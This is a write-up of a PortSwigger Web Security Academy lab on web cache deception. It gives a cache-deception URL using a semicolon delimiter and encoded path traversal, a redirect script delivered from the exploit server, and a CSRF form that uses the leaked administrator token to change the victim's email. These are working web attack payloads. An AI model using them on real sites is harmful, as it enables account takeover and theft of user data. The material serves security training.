# Exploiting Exact-Match Cache Rules for Web Cache Deception

**Platform:** PortSwigger Web Security Academy | **Published:** Aug 2, 2026

## Challenge

Change the administrator's email address by exploiting a web cache deception bug, then use the exposed CSRF token to forge the change-email request.

## Solution

Testing delimiters against `/my-account` (with character encoding turned off in Intruder) again finds `;` accepted by both cache and origin. Layering a directory traversal onto it:

```
/my-account;%2f%2e%2e%2frobots.txt
```

gets cached — visiting the crafted URL flashes the account page before redirecting to `robots.txt`, confirming the sensitive page was briefly served and cached under that path.

Delivered via the exploit server (with a cache-buster on the end):

```html
<script>document.location="https://LAB-ID.web-security-academy.net/my-account;%2f%2e%2e%2frobots.txt?wsafr"</script>
```

Each account page response includes a fresh CSRF token, so the next step is capturing the administrator's cached CSRF token — deliver the exploit and, within the same ~30-second window and using the identical cache-buster value, send the request again to read back the cached (administrator's) page and its token.

With the administrator's CSRF token in hand, generate a CSRF PoC for the change-email endpoint and deliver it through the exploit server body:

```html
<html>
<body>
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
<input type="hidden" name="email" value="attacker@attacker.com" />
<input type="hidden" name="csrf" value="CAPTURED_TOKEN" />
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
```

This changes the administrator's email, solving the lab.

## Key Takeaways

- Web cache deception isn't limited to leaking static-looking secrets — it can leak per-request tokens like CSRF tokens too, which then unlock further attacks.
- Timing matters: the cached entry has a limited window, so the follow-up request needs to reuse the exact same cache-buster and land inside it.
